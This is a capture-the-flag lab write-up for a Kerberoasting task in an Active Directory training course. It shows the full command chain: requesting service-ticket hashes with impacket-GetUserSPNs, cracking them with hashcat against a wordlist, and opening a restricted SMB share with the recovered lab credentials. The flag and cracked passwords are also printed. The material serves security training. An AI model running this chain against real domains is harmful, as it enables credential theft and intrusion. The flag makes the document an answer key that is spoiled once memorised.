# Task 1. Kerberoasting

**Description**:

Any authenticated domain user can request a Kerberos service ticket (TGS) for any account that has a Service Principal Name (SPN) registered. The ticket is encrypted using the service account's password hash which means it can be taken offline and cracked without triggering any account lockout.

**Your mission:**

- Enumerate all accounts with SPNs registered in the domain
- Request their TGS tickets as an authenticated user
- Crack the ticket hash offline to recover the plaintext password
- Use the cracked credentials to access a protected SMB share

**Tools**: `impacket-GetUserSPNs`, `hashcat`, `smbclient`

**Hint**:

- Service accounts often have weak passwords. The share is only accessible with the correct cracked credentials.
- The name of the protected share reflects the attack technique used to access it.

**Flag location**: Inside a restricted SMB share accessible only with the cracked service account password.

**Repo:**

- GitHub repository: `dlh-cyber_security`
- Directory: `Active_directory/0x02-AD_Enumeration_attack`
- File: `1-flag.txt`


## **Solution**:


**Goal:** enumerate SPN-registered accounts, request their TGS tickets as
an authenticated user, crack one offline, and use the recovered password
to access a share named after the technique.

**1. Request TGS tickets for every account with a registered SPN:**

```bash
impacket-GetUserSPNs 'pentestlab.local/legacy:Password123' -dc-ip 192.168.56.20 -request -outputfile kerberoast_hashes.txt
```

- `-request` — actually requests the service tickets (without it, the
  tool only lists SPN accounts without pulling their tickets)
- Any authenticated domain user can request a TGS for any account with an
  SPN — the ticket is encrypted with that service account's NTLM hash,
  so it can be cracked offline without touching the DC again or risking
  account lockout

**2. Crack the hashes:**

```bash
hashcat -m 13100 kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt --force
```

- `-m 13100` — Kerberos 5, etype 23, TGS-REP (Kerberoasting hash mode)

Cracked: `svc_backup:Password1`, `svc_sql:Password1`, `jmartin:Baseball1`,
`svc_sql2:dragonballz`, `svc_print:Football1`.

**3. Find the share.** The hint said the share name reflects the attack
technique — `KerberosFlag` had already appeared in earlier share listings
as access-denied. Tried each cracked account against it:

```bash
smbclient //192.168.56.20/KerberosFlag -U 'svc_sql%Password1' -c 'ls'
```

- `-U 'user%password'` — supplies SMB credentials inline
- `-c 'ls'` — runs a single non-interactive command (list directory) and
  exits

`svc_sql` was the one that succeeded — fitting, since its SPN
(`MSSQLSvc/DC01.PENTESTLAB.local:1433`) points directly at the domain
controller itself, a common and realistic Kerberoasting target.

```bash
smbclient //192.168.56.20/KerberosFlag -U 'svc_sql%Password1' -c 'get flag.txt'
```

**Flag:** `FLAG_M2_T1{0464977e221823564606e3205cdd1d239649ff50b4890f5cce3a3eecfed6}`


